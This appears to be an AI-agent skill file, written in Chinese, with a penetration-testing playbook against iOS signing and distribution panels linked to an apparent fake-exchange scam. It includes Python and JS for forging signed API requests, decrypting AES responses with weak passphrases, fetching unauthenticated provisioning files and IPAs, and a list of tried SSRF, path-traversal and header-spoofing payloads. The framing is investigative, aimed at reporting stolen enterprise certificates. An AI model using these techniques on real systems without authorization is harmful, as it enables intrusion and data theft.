---
name: ios-signing-distribution-panel
aliases: ["这个签名站能上传吗", "苹果签名分发后台", "超级签面板打进去", "签名面板有没有上传口"]
description: "Use when an iOS signing/distribution panel is found."
version: 0.1.0
tags: [pentest, ios, ipa, mobileprovision, laravel, signing, distribution, supply-chain]
---

# iOS 签名分发平台（自建分发 SaaS）渗透

触发词: iOS 分发页、`/api/c/<code>`、`loading` 空白页、itms-services、签名安装、mobileconfig、embedded.mobileprovision、UDID 安装、TestFlight 替代站。

来源: 2026-10 <HOST>（<SYSTEM> 假交易所）配套分发集群实战。从一台 `:8443` 的分发机一路打到「完整 IPA + 全平台 APP 记录 + 两张盗用国企企业证书」。

## 0. 这类面板长什么样

典型资产形态（非 CF，裸 IP 集群，泛解析）:

```
*.<rand1>.cn  → A 记录到 3 台同网段机器（负载均衡，响应一致）
  :22    SSH（几乎总是仅密钥）
  :80    403 空 HTML / 308
  :443   403 空 HTML（Nginx 有 server 块但无默认站点）
  :8443  真应用 —— GET / 403，GET /api/c/<8位code> 200
```

**只有 `:8443` 有业务**。443 不通不代表机器没用，别放弃。裸 IP 必须带 SNI（见 `geofenced-target-access` §2.2）。

## 1. 第一层：加密分发页

`GET /api/c/<code>` 返回 80KB 左右 HTML，特征是:

```html
<script>window.data_char = 'ð©ñãäåììþä©±Ð©ñüæâóá...'</script>
<script>window.data_ver = '1.0'</script>
<title>loading</title>
<script>"use strict";(self["webpackChunkmy_project"]=...)</script>
```

- `data_char` 是**单字节偏移**的配置（可打印乱码，非标准 base64/MD5）
- 页面里还有一个 LZ-string 风格的长 base64（`yM9KEx...`）
- **不要试图静态解**：偏移量在 webpack chunk 里，硬猜浪费时间

**正确姿势: 让浏览器跑它。** 用 Playwright 打开页面，`networkidle` 后读 `location.href` —— JS 会算完 `data_char` 再 `location.replace` 到真实分发域名（每次访问**轮换**，实测一次跑出 `aqjqf/mgmco/cooyp/wclfb` 四个不同子域）。

```python
await pg.goto(f"https://{host}:8443/api/c/{code}", wait_until="networkidle")
print(pg.url)   # → https://aqjqf.<rand>.com/<code>  真实入口
```

同时挂 `page.on("request")` 抓它后续请求，直接拿到:
- `/static/js/app.<hash>.js`（主包）和 `chunk-<hash>.js`（**未混淆，含明文 API 路径**）
- `POST /api/app/getinfo` 的**真实 body 和 host** —— 这一步决定后面全部

## 2. 第二层：协议 —— 签名头 + AES 响应

Laravel 应用。抓包得到请求/响应双向加密。源码在未混淆的 chunk 里，直接抄:

### 2.1 请求签名 `X-Sign`

```js
function z(t){
  var e="", i=Object.keys(t);
  for(var n in i.sort()) e = e + i[n] + "=" + t[i[n]] + "&";
  return e += "key=aaa-bbbbbb-CCCCCCdd", E()(e);   // E() = MD5
}
// 请求头: X-Sign: <md5>   X-Version: 2
```

即 **`md5(sorted(k=v&...) + "key=<固定盐>")`**。盐是硬编码字符串，形如 `aaa-bbbbbb-CCCCCCdd`。

Python 等价:

```python
def sign(d):
    s = "".join(f"{k}={v}&" for k,v in sorted(d.items())) + f"key={SIGN_KEY}"
    return hashlib.md5(s.encode()).hexdigest()
```

### 2.2 响应解密

```js
if ("jm" === t.headers["x-jm"])
  JSON.parse(CryptoJS.AES.decrypt(t.data, "123").toString(CryptoJS.enc.Utf8))
```

- 响应头 `x-jm: jm` 表示「已加密」
- `CryptoJS.AES.decrypt(data, <passphrase>)` = **OpenSSL salted 格式**，body 是 base64 的 `Salted__` + 8字节 salt + 密文
- 密钥派生 EVP_BytesToKey(MD5)，AES-256-CBC

```python
def evp(pw, salt, klen=48):
    d=b""; prev=b""
    while len(d)<klen:
        prev=hashlib.md5(prev+pw+salt).digest(); d+=prev
    return d[:32], d[32:48]

def dec(b64):
    raw=base64.b64decode(b64)
    assert raw[:8]==b"Salted__"
    k,iv=evp(PASSPHRASE.encode(), raw[8:16])
    return unpad(AES.new(k,AES.MODE_CBC,iv).decrypt(raw[16:]),16).decode()
```

> **密码常常就是弱口令**（实测 `"123"`）。看到 `x-jm` 头先按 `123`/`123456`/`admin` 试，再考虑爆破。

## 3. 第三层：API 面

拿到签名+密钥后就能自己签发任意请求。核心三个:

```http
POST /api/app/getinfo   {sign_id, host_path, timestamp}
POST /api/app/install   {sign_id, web_udid, install_model, host_path, timestamp}
POST /api/app/webclip   {sign_id, host_path, timestamp}
GET  /api/public/embedded.mobileprovision    ← 常无鉴权
GET  /api/public/dconfig.mobileconfig        ← 常无鉴权
```

### 3.1 getinfo 的产出（信息密度最高）

```json
{
  "id": 103732, "sign_id": "<SIGN_ID>", "app_name": "<APP_NAME>",
  "app_id": "app.rose2136.zenith1511", "app_version": "3.3.8",
  "launch_amount": 277078,                 // ← 装机/启动量，判规模
  "path_ipa_original_up": "apply/<sign>/<a>_<b>.ipa",   // ← 原始 IPA 相对路径
  "down_host_ios": "https://ka.<rand>.com/<hash>.ipa?sign=..&t=..",
  "down_host_ios_china": "https://cdn1.<rand>.cn/...",
  "down_host_ios_oss": "https://oss.<rand>.cn/...&auth_key=...",
  "s3_host": "https://ccsf.<rand>.com/",   // 文件存储根
  "remove_dylib": "buqusuo", "sign_ver": "v2", "web_udid": "..."
}
```

**每一轮调用都会吐出一整套全新的随机域名** —— 这是最快的资产扩张点，拿到就立即 DNS 解析 + 端口扫。

### 3.2 install 的两种模式

```
install_model=v2 → {status:"down_mdm",  mdm_path:"/public/mobileconfig/<MMDD>/<sign>/signed_mdm_<web_udid>.mobileconfig"}
install_model=v3 → {status:"down_plist", plist_path:".../down_<web_udid>.plist"}
```

- 路径里 `<MMDD>` 是当天日期，`<web_udid>` 来自 getinfo
- **`web_udid` 被直接拼进文件名 → 想测路径穿越。实测有格式白名单（`..%2f`、`/`、`../../` 全回 422「web_udid 格式错误」）**，别在这上面耗太久，试一次就换方向
- 生成后的配置文件**立刻访问常 404**（可能延迟或按需清理），别把它当稳定端点

### 3.3 host_path 的诱人陷阱

`host_path` 是自由字符串且被客户端传给服务端，看着像 SSRF —— **实测完全不参与服务端查询**。打 `http://127.0.0.1:3306`、`169.254.169.254`、`gopher://` 返回值字段一字不差。**先做一次对照组再下投入决定**（本题一次 6 个 payload 就够判死）。

## 4. 核心产出：mobileprovision → 盗用企业证书

`GET /api/public/embedded.mobileprovision` 通常**不需要任何鉴权**，返回 12KB 左右的 CMS/PKCS7。剥出 plist:

```bash
python3 - <<'PY'
d=open('mp.bin','rb').read()
i=d.find(b'<?xml'); j=d.find(b'</plist>')
open('mp.plist','wb').write(d[i:j+8])
PY
python3 -c "import plistlib;p=plistlib.load(open('mp.plist','rb'));\
print(p['TeamName'], p['TeamIdentifier'], p['AppIDName'], p.get('ProvisionsAllDevices'), p.get('ExpirationDate'))"
```

要看四个字段:

| 字段 | 意义 |
|------|------|
| `TeamName` | **证书真实归属** — 出现国企/上市公司名（实测「中国铁道科学研究院」「德邦物流」）= **盗用企业证书** |
| `TeamIdentifier` | Apple 团队 ID，举报时必填 |
| `ProvisionsAllDevices` | `True` = 企业级全设备部署，杀伤面最大 |
| `ExpirationDate` | 过期证书仍可用（设备已信任） |

**这是本类目标最高价值的交付物**: 盗用 `TeamName` 对外举报 → Apple 吊销 → 该盘**所有 iOS 用户当场装不上、打不开**。比拖库见效快得多。

同时 `dconfig.mobileconfig` 常带 Cloudflare Gateway / DNS 配置（如 `xxxx.cloudflare-gateway.com`），说明他们用 DNS 劫持做「防闪退」—— 也是定性材料。

## 5. 拿 IPA：绕签名 URL 的短时效

`down_host_ios*` 的 `?sign=..&t=<unix>` 有效期只有几秒到几十秒。

- 用 `path_ipa_original_up` 拼 `https://<s3_host>/apply/<sign>/<file>.ipa` —— **这个通常不带签名、可直取**，实测 21,151,505 字节完整包
- 文件存储**禁止列目录**（`/` `/?list-type=2` `?prefix=` 全 403），只能按已知路径读
- OSS 的 `auth_key` 签名**只对单个对象有效**，拿它列举会回 `AccessDenied: The bucket you access does not belong to you`

## 6. 拿 IPA 之后（价值最大的一步）

IPA 里的 uni-app 业务代码是**明文**，不需要脱壳:

```bash
unzip -o app.ipa -d x/
find x -name app-service.js    # 1MB 级明文，端点/mock/密钥全在里面
```

实测从这里拿到的（Web 包没有的）:
- `CFBundleIdentifier` 与分发平台记录对应
- 开发机路径（`C:\Users\<USER>\VSProjects\...` 或 `/Users/xxx/...`）→ 判开发环境迁移/换人
- **APP 独有的接口**，例如只存在于 APP 的密码重置链 `/app/auth/forgot-password/identity/start` + `/reset`
- 阿里云人脸 SDK bundle（`APBToygerFacade*`、`ToygerService`）= 实名走人脸的证据

> 端点差集方法见 `geofenced-target-access` §7.6.1。

## 7. 判死清单（实测无路，别重复投入）

| 面 | 实测结果 |
|----|---------|
| `sign_id` 枚举 | 8 位 base62 **纯随机**；时间派生/MD5/SHA/base62 共 27 种派生全不命中 |
| `/api/admin/*` | Nginx 403（目录禁访）→ 加 `X-Forwarded-For`/`X-Real-IP`/`CF-Connecting-IP` 等 9 种信任头全部 404，**无 IP 白名单绕过面** |
| `/admin` `/manage` `/panel` | 全部回同一个 997 字节 SPA fallback，是客户端路由不是真后台 |
| `/telescope` `/horizon` `/_ignition/*` `.env` `laravel.log` | 全 404 或 SPA 兜底 |
| 500 触发看堆栈 | 数组/null/对象/超大数全被 422 验证层挡住，返回体 4 字节 → `APP_DEBUG=false` |
| ZIP/上传 RCE | `web_udid` 有格式白名单，无文件写入面 |
| 数据库端口 | 3306/6379/27017 全关（TLS 握手重置，非超时） |

**结论口径**: 这类面板通常「客户端侧全打通（能改任意 APP 记录、能取任意 IPA、能拿签名证书）但服务端无 RCE」。交付重点放在 **证书盗用 + 分发规模 + IPA 源码**，不要执念于拿 shell。

## 8. 交付口径

- **盗用证书**（TeamName/TeamID/有效期/ProvisionsAllDevices）+ `mp.bin` 原文件
- **分发规模**: `launch_amount`、`time_create`、`app_version`
- **完整 IPA** + `app-service.js`（含端点全集）
- **下载链域名族**（每轮 getinfo 都会新增，整理成资产表）
- 报告里分开写「客户端全控」与「服务端未取」，别互相充数

## Related

- 地域墙/双向出口池/裸 IP 必须带 SNI → `geofenced-target-access`
- 落地页 + 云分发桶（COS/S3/CloudFront）→ `app-channel-landing-dist`
- iOS 收割链真伪甄别 → `ios-harvest-chain-recon`
- IPA 内 API 契约抽取 → `mobile-app-api-contract-extraction`
